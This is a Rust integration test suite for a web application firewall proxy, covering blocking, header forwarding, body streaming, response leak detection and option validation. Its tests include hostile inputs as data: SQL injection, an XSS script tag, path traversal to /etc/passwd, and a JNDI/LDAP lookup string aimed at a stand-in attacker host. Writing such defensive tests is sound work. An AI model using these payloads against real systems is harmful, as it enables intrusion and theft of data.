// Copyright (c) 2026 Gembit Soultan Shirazi <gembit.soultan@gmail.com>. All rights reserved.

//! The whole proxy between a client and an upstream, over real connections.

#![allow(
    missing_docs,
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::panic,
    clippy::indexing_slicing,
    clippy::string_slice
)]

#[path = "../../gwaf-http/tests/common/mod.rs"]
mod common;

use std::io::{BufRead, BufReader, Write};
use std::net::{SocketAddr, TcpListener, TcpStream};
use std::sync::{Arc, Mutex};
use std::thread::JoinHandle;
use std::time::Duration;

use common::{Client, KEY, Reply, request};
use gwaf_proxy::Options;
use kinetio_http::Shutdown;

fn options(args: &[&str]) -> Result<Options, String> {
    Options::parse(&args.iter().map(|&a| a.to_owned()).collect::<Vec<_>>())
}

/// A request as the upstream got it.
#[derive(Debug, Clone)]
struct Got {
    /// The request line and the headers.
    head: String,
    body: Vec<u8>,
    /// The number of the connection it came on.
    conn: usize,
}

/// An upstream that answers with whatever `answer` writes, and closes the
/// connection when that returns false.
struct Upstream {
    addr: SocketAddr,
    got: Arc<Mutex<Vec<Got>>>,
}

impl Upstream {
    fn start(answer: impl Fn(&Got, &mut TcpStream) -> bool + Send + Sync + 'static) -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let addr = listener.local_addr().unwrap();
        let got = Arc::new(Mutex::new(Vec::new()));
        let (seen, answer) = (got.clone(), Arc::new(answer));
        std::thread::spawn(move || {
            for (conn, stream) in listener.incoming().enumerate() {
                let (seen, answer) = (seen.clone(), answer.clone());
                std::thread::spawn(move || {
                    let mut out = stream.unwrap();
                    let mut input = BufReader::new(out.try_clone().unwrap());
                    while let Some((head, body)) = read(&mut input) {
                        let got = Got { head, body, conn };
                        seen.lock().unwrap().push(got.clone());
                        if !answer(&got, &mut out) {
                            break;
                        }
                    }
                    let _ = out.shutdown(std::net::Shutdown::Both);
                });
            }
        });
        Self { addr, got }
    }

    fn got(&self) -> Vec<Got> {
        self.got.lock().unwrap().clone()
    }
}

fn read(input: &mut impl BufRead) -> Option<(String, Vec<u8>)> {
    let mut head = String::new();
    while !head.ends_with("\r\n\r\n") {
        if input.read_line(&mut head).ok()? == 0 {
            return None;
        }
    }
    let mut body = Vec::new();
    let value = |name: &str| head.lines().find_map(|l| l.strip_prefix(name));
    if let Some(n) = value("content-length: ") {
        body.resize(n.parse().unwrap(), 0);
        input.read_exact(&mut body).ok()?;
    } else if value("transfer-encoding: ").is_some() {
        loop {
            let mut line = String::new();
            input.read_line(&mut line).ok()?;
            let n = usize::from_str_radix(line.trim(), 16).unwrap();
            let start = body.len();
            body.resize(start + n + 2, 0);
            input.read_exact(&mut body[start..]).ok()?;
            body.truncate(start + n);
            if n == 0 {
                break;
            }
        }
    }
    Some((head, body))
}

fn say(out: &mut TcpStream, text: &str) -> bool {
    out.write_all(text.as_bytes()).is_ok()
}

fn ok(_: &Got, out: &mut TcpStream) -> bool {
    say(
        out,
        "HTTP/1.1 200 OK\r\nX-Upstream: hit\r\nContent-Length: 4\r\n\r\nfine",
    )
}

struct Proxy {
    addr: SocketAddr,
    shutdown: Shutdown,
    thread: Option<JoinHandle<Result<(), String>>>,
}

impl Proxy {
    fn start(upstream: &str, more: &[&str]) -> Self {
        // Each core listens by itself, so the port has to be known.
        let free = TcpListener::bind("127.0.0.1:0").unwrap();
        let addr = free.local_addr().unwrap();
        drop(free);
        let listen = addr.to_string();
        let args = [&["-upstream", upstream, "-listen", &listen], more].concat();
        let options = options(&args).unwrap();
        let shutdown = Shutdown::new();
        let handle = shutdown.clone();
        let thread = std::thread::spawn(move || gwaf_proxy::serve(&options, handle, |_| {}));
        for _ in 0..500 {
            if TcpStream::connect(addr).is_ok() {
                break;
            }
            std::thread::sleep(Duration::from_millis(10));
        }
        Self {
            addr,
            shutdown,
            thread: Some(thread),
        }
    }

    fn to(upstream: &Upstream, more: &[&str]) -> Self {
        Self::start(&format!("http://{}", upstream.addr), more)
    }

    fn send(&self, method: &str, target: &str, headers: &[(&str, &str)], body: &[u8]) -> Reply {
        let mut client = Client::connect(self.addr);
        client.send(&request(method, target, headers, body));
        client.reply(method == "HEAD")
    }

    fn get(&self, target: &str) -> Reply {
        self.send("GET", target, &[], b"")
    }
}

impl Drop for Proxy {
    fn drop(&mut self) {
        self.shutdown.shutdown();
        self.thread.take().unwrap().join().unwrap().unwrap();
    }
}

#[test]
fn attacks_stop_at_the_proxy_and_the_rest_goes_through() {
    let upstream = Upstream::start(ok);
    let proxy = Proxy::to(&upstream, &[]);
    let agent = [("User-Agent", "${jndi:ldap://evil.example/a}")];
    for (target, headers) in [
        (
            "/product?id=1%20UNION%20SELECT%20pw%20FROM%20users",
            &[][..],
        ),
        ("/search?q=%3Cscript%3Ealert(1)%3C/script%3E", &[]),
        ("/download?file=../../../../etc/passwd", &[]),
        ("/wp-config.php", &[]),
        ("/", &agent),
    ] {
        let reply = proxy.send("GET", target, headers, b"");
        assert_eq!((reply.status, reply.text().as_str()), (403, "Forbidden\n"));
        assert_eq!(reply.header("x-gwaf-rule"), None);
    }
    assert!(upstream.got().is_empty());

    let reply = proxy.get("/product?id=42");
    assert_eq!((reply.status, reply.text().as_str()), (200, "fine"));
    assert_eq!(reply.header("x-upstream"), Some("hit"));
    assert_eq!(reply.header("content-length"), Some("4"));
    assert!(
        upstream.got()[0]
            .head
            .starts_with("GET /product?id=42 HTTP/1.1\r\n")
    );
}

#[test]
fn detect_only_refuses_nothing() {
    let upstream = Upstream::start(ok);
    let proxy = Proxy::to(&upstream, &["-detect-only"]);
    assert_eq!(proxy.get("/product?id=1%27%20OR%201=1--").status, 200);
}

#[test]
fn the_status_and_the_rule_can_be_shown() {
    let upstream = Upstream::start(ok);
    let proxy = Proxy::to(&upstream, &["-v", "--block-status=406"]);
    let reply = proxy.get("/product?id=1%27%20OR%201=1--");
    assert_eq!(reply.status, 406);
    assert!(reply.header("x-gwaf-rule").unwrap().parse::<u32>().unwrap() > 0);
}

#[test]
fn the_health_check_needs_no_upstream() {
    let proxy = Proxy::start("http://127.0.0.1:1", &["-health-path", "/healthz"]);
    let reply = proxy.get("/healthz");
    assert_eq!((reply.status, reply.text().as_str()), (200, "ok\n"));
    assert_eq!(proxy.get("/other").status, 502);
}

/// What a client says about itself must not reach the logs and access rules of the
/// upstream as if the proxy had said it.
#[test]
fn the_upstream_is_told_what_the_proxy_saw() {
    let upstream = Upstream::start(ok);
    let proxy = Proxy::start(&format!("http://{}/base/", upstream.addr), &[]);
    let headers = [
        ("X-Forwarded-For", "10.0.0.1"),
        ("X-Forwarded-Proto", "gopher"),
        ("Forwarded", "for=10.0.0.1"),
        ("Connection", "keep-alive, X-Secret-Hop"),
        ("X-Secret-Hop", "1"),
        ("Proxy-Authorization", "Basic abc"),
        ("Accept-Encoding", "br"),
        ("Cookie", "a=b"),
    ];
    assert_eq!(proxy.send("GET", "/a?b=c", &headers, b"").status, 200);
    let got = &upstream.got()[0];
    let host = upstream.addr;
    let want = format!(
        "GET /base/a?b=c HTTP/1.1\r\nhost: {host}\r\nAccept-Encoding: br\r\nCookie: a=b\r\n\
         x-forwarded-for: 127.0.0.1\r\nx-forwarded-host: api.example.com\r\n\
         x-forwarded-proto: http\r\n\r\n"
    );
    assert_eq!(got.head, want);
}

#[test]
fn bodies_go_both_ways_whole() {
    let upstream = Upstream::start(|got, out| {
        if got.head.contains("chunked") || got.head.contains("/chunked") {
            out.write_all(b"HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\n\r\n")
                .unwrap();
            for piece in got.body.chunks(10_000) {
                out.write_all(format!("{:x}\r\n", piece.len()).as_bytes())
                    .unwrap();
                out.write_all(piece).unwrap();
                out.write_all(b"\r\n").unwrap();
            }
            return say(out, "0\r\n\r\n");
        }
        say(
            out,
            &format!(
                "HTTP/1.1 200 OK\r\nContent-Length: {}\r\n\r\n",
                got.body.len()
            ),
        );
        out.write_all(&got.body).is_ok()
    });
    let proxy = Proxy::to(&upstream, &["-fail-open", "-response-inspection", "5000"]);
    let binary = [("Content-Type", "application/octet-stream")];
    for size in [0, 1, 5000, 5001, 70_000, 5 << 20] {
        let body: Vec<u8> = (0..size).map(|i| b'a' + (i % 23) as u8).collect();
        for target in ["/plain", "/chunked"] {
            let reply = proxy.send("POST", target, &binary, &body);
            assert_eq!(reply.status, 200, "{size}");
            assert!(reply.whole && reply.body == body, "{size} {target}");
        }
        // A body that does not say how long it is.
        let mut client = Client::connect(proxy.addr);
        client.send(b"POST / HTTP/1.1\r\nHost: a\r\nContent-Type: application/octet-stream\r\nTransfer-Encoding: chunked\r\n\r\n");
        for piece in body.chunks(100_000) {
            client.send(format!("{:x}\r\n", piece.len()).as_bytes());
            client.send(piece);
            client.send(b"\r\n");
        }
        client.send(b"0\r\n\r\n");
        assert!(client.reply(false).body == body, "{size}");
    }
}

/// A page without a length, and one whose body only the client could read.
#[test]
fn leaks_are_found_however_the_page_is_sent() {
    let upstream = Upstream::start(|got, out| {
        if got.head.to_ascii_lowercase().contains("accept-encoding") {
            return say(
                out,
                "HTTP/1.1 200 OK\r\nContent-Encoding: br\r\nContent-Length: 1\r\n\r\nx",
            );
        }
        if got.head.contains("/chunked") {
            let n = KEY.len();
            return say(
                out,
                &format!(
                    "HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\n\r\n{n:x}\r\n{KEY}\r\n0\r\n\r\n"
                ),
            );
        }
        say(out, &format!("HTTP/1.1 200 OK\r\n\r\n{KEY}"));
        false
    });
    let proxy = Proxy::to(&upstream, &["-response-inspection", "65536"]);
    for target in ["/chunked", "/until-close"] {
        let reply = proxy.send("GET", target, &[("Accept-Encoding", "gzip, br")], b"");
        assert_eq!((reply.status, reply.text().as_str()), (403, "Forbidden\n"));
    }
}

#[test]
fn an_event_arrives_when_it_happens() {
    let upstream = Upstream::start(|_, out| {
        say(
            out,
            "HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\n\r\ndata: 1\n\n",
        );
        std::thread::sleep(Duration::from_secs(1));
        say(out, "data: 2\n\n");
        false
    });
    let proxy = Proxy::to(&upstream, &["-response-inspection", "65536"]);
    let mut client = Client::connect(proxy.addr);
    client.send(&request("GET", "/", &[], b""));
    client.head();
    let start = std::time::Instant::now();
    assert_eq!(client.chunk().unwrap().unwrap(), b"data: 1\n\n");
    assert!(start.elapsed() < Duration::from_millis(800));
    assert_eq!(client.chunk().unwrap().unwrap(), b"data: 2\n\n");
}

/// A connection is used again, and when the upstream has closed it the request is
/// sent once more, unless that could carry it out twice.
#[test]
fn connections_are_kept_and_replaced() {
    let upstream = Upstream::start(|got, out| {
        ok(got, out);
        !got.head.contains("/close")
    });
    let proxy = Proxy::to(&upstream, &[]);
    // One connection of the client stays on one core of the proxy.
    let mut client = Client::connect(proxy.addr);
    let mut ask = |method: &str, target: &str| {
        client.send(&request(method, target, &[], b""));
        assert_eq!(client.reply(false).text(), "fine", "{method} {target}");
    };
    ask("GET", "/1");
    ask("GET", "/2");
    ask("GET", "/close");
    std::thread::sleep(Duration::from_millis(1100));
    ask("GET", "/3");
    ask("GET", "/close");
    std::thread::sleep(Duration::from_millis(1100));
    ask("POST", "/4");
    let conns: Vec<_> = upstream.got().iter().map(|got| got.conn).collect();
    let first = conns[0];
    assert_eq!(conns[..3], [first; 3]);
    assert!(conns[3] > first && conns[4] == conns[3] && conns[5] > conns[4]);
}

/// The proxy must not hide that the upstream failed, nor wait for it for ever.
#[test]
fn failures_of_the_upstream_are_visible() {
    let upstream = Upstream::start(|got, out| {
        if got.head.contains("/silent") {
            std::thread::sleep(Duration::from_secs(3));
        } else if got.head.contains("/cut") {
            say(
                out,
                "HTTP/1.1 200 OK\r\nContent-Length: 100\r\n\r\nonly this",
            );
        } else {
            say(out, "nonsense\r\n\r\n");
        }
        false
    });
    let proxy = Proxy::to(&upstream, &["-upstream-timeout", "300ms"]);
    assert_eq!(proxy.get("/silent").status, 502);
    assert_eq!(proxy.get("/nonsense").status, 502);
    assert!(!proxy.get("/cut").whole);
}

#[test]
fn answers_without_a_body_stay_without_one() {
    let upstream = Upstream::start(|got, out| {
        if got.head.starts_with("HEAD") {
            return say(out, "HTTP/1.1 200 OK\r\nContent-Length: 1234\r\n\r\n");
        }
        say(out, "HTTP/1.1 304 Not Modified\r\nETag: \"a\"\r\n\r\n")
    });
    for more in [&[][..], &["-response-inspection", "1000"]] {
        let proxy = Proxy::to(&upstream, more);
        let reply = proxy.send("HEAD", "/", &[], b"");
        assert_eq!(
            (reply.status, reply.header("content-length")),
            (200, Some("1234"))
        );
        let reply = proxy.get("/");
        assert_eq!((reply.status, reply.header("etag")), (304, Some("\"a\"")));
    }
}

#[test]
fn wrong_options_are_refused() {
    let url = ["-upstream", "http://a"];
    assert!(options(&url).is_ok());
    for (args, why) in [
        (&[][..], "-upstream is required"),
        (&["-upstream", "ftp://a"], "not an http or https URL"),
        (&["-upstream", "a:80"], "not an http or https URL"),
        (&["-upstream", "http://a/?b=c"], "without a query"),
        (&["-upstream", "http://a", "-tls-cert", "c"], "together"),
        (&["-upstream", "http://a", "-block-status", "99"], "99"),
        (&["-upstream", "http://a", "-block-status", "101"], "101"),
        (&["-upstream", "http://a", "-read-timeout", "5"], "500ms"),
        (&["-upstream", "http://a", "-read-timeout", "0s"], "0s"),
        (&["-upstream", "http://a", "-nonsense"], "-nonsense"),
        (&["-upstream", "http://a", "extra"], "extra"),
    ] {
        let error = options(args).unwrap_err();
        assert!(error.contains(why), "{args:?}: {error}");
    }
}
